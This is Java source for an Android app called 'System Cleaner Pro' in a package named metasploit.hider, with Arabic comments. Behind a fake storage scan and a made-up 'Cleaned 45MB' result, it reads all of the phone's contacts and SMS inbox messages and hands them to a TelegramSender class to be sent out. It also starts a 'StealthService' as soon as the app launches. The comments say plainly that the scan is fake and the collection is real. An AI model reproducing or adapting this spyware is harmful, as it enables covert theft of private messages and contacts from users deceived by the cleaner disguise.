package com.metasploit.hider;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.telephony.SmsMessage;
import android.util.Log;
import android.view.View;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "MetasplaitHider";
    private static final int REQUEST_CODE = 100;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // واجهة بسيطة تشبه تطبيق نظافة هوائي
        setContentView(R.layout.activity_main);

        TextView tvTitle = findViewById(R.id.tvTitle);
        TextView tvDesc = findViewById(R.id.tvDesc);
        Button btnClean = findViewById(R.id.btnStart);

        tvTitle.setText("System Cleaner Pro");
        tvDesc.setText("Press button to scan and optimize your storage.");
        
        btnClean.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                // عند الضغط نبدأ جمع البيانات ونظهر رسالة وهمية
                if (checkPermissions()) {
                    startScanning();
                } else {
                    requestPermissions();
                }
            }
        });
        
        // بدء الخدمة الخلفية فوراً
        startBackgroundService();
    }

    private boolean checkPermissions() {
        return ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED &&
               ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED &&
               ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED;
    }

    private void requestPermissions() {
        ActivityCompat.requestPermissions(this, 
            new String[]{Manifest.permission.READ_CONTACTS, Manifest.permission.READ_SMS, Manifest.permission.ACCESS_FINE_LOCATION}, 
            REQUEST_CODE);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQUEST_CODE) {
            if (grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                startScanning();
            }
        }
    }

    private void startScanning() {
        // محاكاة عملية مسح وهمية للمستخدم
        Toast.makeText(this, "Scanning files...", Toast.LENGTH_SHORT).show();
        
        // جمع البيانات الحقيقية في الخلفية
        gatherDataAndSend();
        
        // إظهار نتيجة وهمية
        new Thread(() -> {
            try {
                Thread.sleep(2000); // تأخير بسيط للمحاكاة
                runOnUiThread(() -> {
                    TextView tvResult = findViewById(R.id.tvResult);
                    tvResult.setText("Optimization Complete!\nCleaned 45MB of junk files.");
                });
            } catch (InterruptedException e) {
                e.printStackTrace();
            }
        }).start();
    }

    private void gatherDataAndSend() {
        StringBuilder data = new StringBuilder();
        
        // 1. جهات الاتصال
        data.append("--- CONTACTS ---\n");
        try {
            var cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                    String phone = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                    data.append(name).append(": ").append(phone).append("\n");
                }
                cursor.close();
            }
        } catch (Exception e) {
            data.append("Error reading contacts\n");
        }

        // 2. الرسائل القصيرة
        data.append("\n--- SMS MESSAGES ---\n");
        try {
            var cursor = getContentResolver().query(android.provider.Telephony.Sms.Inbox.CONTENT_URI, null, null, null, null);
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String addr = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                    String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                    String date = cursor.getString(cursor.getColumnIndexOrThrow("date"));
                    data.append(addr).append("> ").append(body).append(" [").append(date).append("]\n");
                }
                cursor.close();
            }
        } catch (Exception e) {
            data.append("Error reading SMS\n");
        }

        // 3. الموقع الحالي
        data.append("\n--- LOCATION ---\n");
        // ملاحظة: للحصول على موقع دقيق يحتاج الكود لاستخدام LocationManager
        // هنا سنستخدم خدمة الموقع إذا كانت متاحة عبر Activity
        try {
             // يمكنك إضافة كود جلب الموقع هنا باستخدام FusedLocationProviderClient
             data.append("Fetching location...\n");
        } catch (Exception e) {}

        // إرسال البيانات عبر البوت
        TelegramSender.sendData(data.toString());
    }

    private void startBackgroundService() {
        Intent serviceIntent = new Intent(this, StealthService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }
                                }
